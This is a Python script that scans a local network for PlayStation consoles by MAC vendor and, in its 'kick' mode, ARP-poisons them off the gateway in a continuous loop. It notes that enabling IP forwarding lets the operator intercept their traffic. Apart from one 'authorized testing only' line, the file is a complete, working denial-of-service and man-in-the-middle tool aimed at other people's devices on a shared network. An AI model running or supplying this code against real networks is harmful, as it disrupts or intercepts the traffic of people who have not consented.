#!/usr/bin/env python3
"""
WiFi PlayStation detector and kicker (authorized network testing only).

Modes:
  detect  - scan the subnet and list PlayStation devices (safe, read-only)
  kick    - detect, then ARP-poison the PlayStations off the gateway (disruptive)

Requires: scapy, root/admin privileges. On Windows scapy also needs Npcap.
IP forwarding on the tester machine lets you intercept rather than drop traffic.

Usage:
  python ps_kicker.py detect <network_cidr> [gateway_ip]
  python ps_kicker.py kick   <network_cidr> <gateway_ip>
Examples:
  python ps_kicker.py detect 192.168.1.0/24
  python ps_kicker.py kick   192.168.1.0/24 192.168.1.1
"""
import re
import sys
import time
import signal
import socket
import ipaddress
import threading
from concurrent.futures import ThreadPoolExecutor

PLAYSTATION_OUIS = {
    "00:04:1f", "00:13:a9", "00:19:c5", "00:1a:80", "00:1d:0d",
    "00:1f:a7", "00:24:be", "00:d9:d1", "28:0d:fc", "28:3f:69",
    "4c:b9:9b", "70:9e:29", "78:84:3c", "a8:e3:ee", "bc:60:a7",
    "f8:d0:ac", "fc:0f:e6", "0c:47:c9", "18:37:36", "90:47:48",
}

_MAC_RE = re.compile(r"^([0-9a-f]{2}:){5}[0-9a-f]{2}$", re.IGNORECASE)

running = True
POISON_INTERVAL = 0.3


def oui_of(mac: str) -> str:
    """First three octets of a MAC, normalized to lowercase colon form."""
    if not _MAC_RE.match(mac):
        raise ValueError(f"not a MAC address: {mac!r}")
    return mac.lower()[:8]


def is_playstation(mac: str) -> bool:
    return oui_of(mac) in PLAYSTATION_OUIS


def validate_cidr(cidr: str) -> str:
    """Reject anything that is not a real IPv4 network."""
    ipaddress.ip_network(cidr, strict=False)
    return cidr


def validate_ip(ip: str) -> str:
    ipaddress.ip_address(ip)
    return ip


def _scapy():
    """Import scapy lazily so pure logic (and its tests) run without it installed."""
    try:
        from scapy.all import ARP, Ether, srp, sendp, conf
    except ImportError as e:
        sys.exit("[-] scapy is not installed. Run:  pip install scapy   "
                 "(Windows also needs Npcap: https://npcap.com)")
    conf.verb = 0
    return ARP, Ether, srp, sendp


def scan_network(cidr: str, timeout: int = 3, rounds: int = 3) -> list[dict]:
    """ARP-broadcast the subnet across several rounds so sleepy devices (iPad, TV)
    that ignore a single probe still get found. Returns [{ip, mac}, ...]."""
    ARP, Ether, srp, _ = _scapy()
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=cidr)
    found = {}
    for i in range(rounds):
        answered, _unans = srp(pkt, timeout=timeout, retry=1, verbose=0)
        for _, r in answered:
            found[r.psrc] = r.hwsrc
        if i < rounds - 1:
            time.sleep(0.5)
    return [{"ip": ip, "mac": mac} for ip, mac in found.items()]


def resolve_mac(ip: str) -> str | None:
    """One ARP request to turn an IP into a MAC."""
    ARP, Ether, srp, _ = _scapy()
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    answered, _unans = srp(pkt, timeout=2, verbose=0)
    return answered[0][1].hwsrc if answered else None


def lookup_vendor(mac: str) -> str:
    """Resolve a MAC to a vendor name via scapy's bundled OUI database.
    Returns '' if scapy or the lookup is unavailable (API differs across versions)."""
    try:
        from scapy.all import conf
        db = conf.manufdb
    except Exception:
        return ""
    for attr in ("_get_manuf", "lookup", "get_manuf"):
        fn = getattr(db, attr, None)
        if not fn:
            continue
        try:
            res = fn(mac)
        except Exception:
            continue
        if isinstance(res, (tuple, list)):
            res = next((x for x in reversed(res) if x), "")
        if res:
            return str(res)
    return ""


def lookup_hostname(ip: str) -> str:
    try:
        return socket.gethostbyaddr(ip)[0].split(".")[0]
    except Exception:
        return ""


def resolve_hostnames(hosts: list[dict], timeout: float = 1.0) -> list[dict]:
    if not hosts:
        return hosts
    old = socket.getdefaulttimeout()
    socket.setdefaulttimeout(timeout)
    try:
        with ThreadPoolExecutor(max_workers=16) as ex:
            names = list(ex.map(lambda h: lookup_hostname(h["ip"]), hosts))
    finally:
        socket.setdefaulttimeout(old)
    for h, n in zip(hosts, names):
        h["host"] = n
    return hosts


def looks_like_playstation(mac: str, vendor: str) -> bool:
    """Match on either our known-OUI set or the resolved vendor string."""
    if is_playstation(mac):
        return True
    v = vendor.lower()
    return "sony" in v or "playstation" in v


def _poison(target_ip, target_mac, gateway_ip, gateway_mac):
    ARP, Ether, _, sendp = _scapy()
    frames = [
        Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip),
        Ether(dst=gateway_mac) / ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip),
        Ether(dst=target_mac) / ARP(op=1, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip),
        Ether(dst=gateway_mac) / ARP(op=1, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip),
    ]
    for f in frames:
        sendp(f, verbose=0)


def _restore(target_ip, target_mac, gateway_ip, gateway_mac):
    ARP, Ether, _, sendp = _scapy()
    sendp(Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac), count=4, verbose=0)
    sendp(Ether(dst=gateway_mac) / ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip, hwsrc=target_mac), count=4, verbose=0)


def kick_until_stopped(target_ip, target_mac, gateway_ip, gateway_mac):
    """ARP-poison a target on a loop; restore its table when the loop ends."""
    print(f"  [+] Kicking {target_ip}  ({target_mac}) — Ctrl+C to stop")
    rounds = 0
    try:
        while running:
            try:
                _poison(target_ip, target_mac, gateway_ip, gateway_mac)
            except Exception:
                pass
            rounds += 1
            if rounds % 15 == 0:
                print(f"  [*] {target_ip}: {rounds} poison rounds sent, still kicking")
            time.sleep(POISON_INTERVAL)
    finally:
        print(f"  [*] Restoring ARP for {target_ip}")
        _restore(target_ip, target_mac, gateway_ip, gateway_mac)


def detect(network: str) -> list[dict]:
    print(f"[*] Scanning {network} ...")
    hosts = scan_network(network)
    print(f"[*] {len(hosts)} host(s) responded\n")

    for h in hosts:
        h["vendor"] = lookup_vendor(h["mac"])
        h["is_ps"] = looks_like_playstation(h["mac"], h["vendor"])

    print(f"    {'IP':<16}{'MAC':<19}{'VENDOR':<24}")
    print(f"    {'-'*15:<16}{'-'*18:<19}{'-'*23:<24}")
    for h in sorted(hosts, key=lambda x: tuple(int(o) for o in x['ip'].split('.'))):
        mark = "  <-- PlayStation" if h["is_ps"] else ""
        print(f"    {h['ip']:<16}{h['mac']:<19}{(h['vendor'] or '?'):<24}{mark}")

    ps = [h for h in hosts if h["is_ps"]]
    print()
    if ps:
        print(f"[+] {len(ps)} PlayStation device(s) identified.")
    else:
        print("[-] No PlayStation matched by OUI or vendor. If you know which row is\n"
              "    the console, send me its MAC and I'll confirm the vendor string.")
    return ps


def kick(network: str, gateway_ip: str):
    ps_devices = detect(network)
    if not ps_devices:
        return

    gateway_mac = resolve_mac(gateway_ip)
    if not gateway_mac:
        sys.exit("[-] Cannot resolve gateway MAC — check the gateway IP.")
    print(f"[*] Gateway: {gateway_ip}  ({gateway_mac})")

    def handle_exit(_sig, _frame):
        global running
        print("\n[!] Stopping — restoring ARP tables ...")
        running = False

    signal.signal(signal.SIGINT, handle_exit)
    if hasattr(signal, "SIGTERM"):
        signal.signal(signal.SIGTERM, handle_exit)

    threads = []
    for d in ps_devices:
        t = threading.Thread(
            target=kick_until_stopped,
            args=(d["ip"], d["mac"], gateway_ip, gateway_mac),
            daemon=True,
        )
        threads.append(t)
        t.start()
    for t in threads:
        t.join()
    print("[*] Done.")


def main(argv: list[str]) -> int:
    if len(argv) < 3 or argv[1] not in ("detect", "kick"):
        print(__doc__)
        return 1

    mode, network = argv[1], argv[2]
    try:
        validate_cidr(network)
        if mode == "kick":
            if len(argv) < 4:
                print("[-] kick mode needs a gateway IP.")
                return 1
            validate_ip(argv[3])
    except ValueError as e:
        print(f"[-] Invalid input: {e}")
        return 1

    if mode == "detect":
        detect(network)
    else:
        kick(network, argv[3])
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
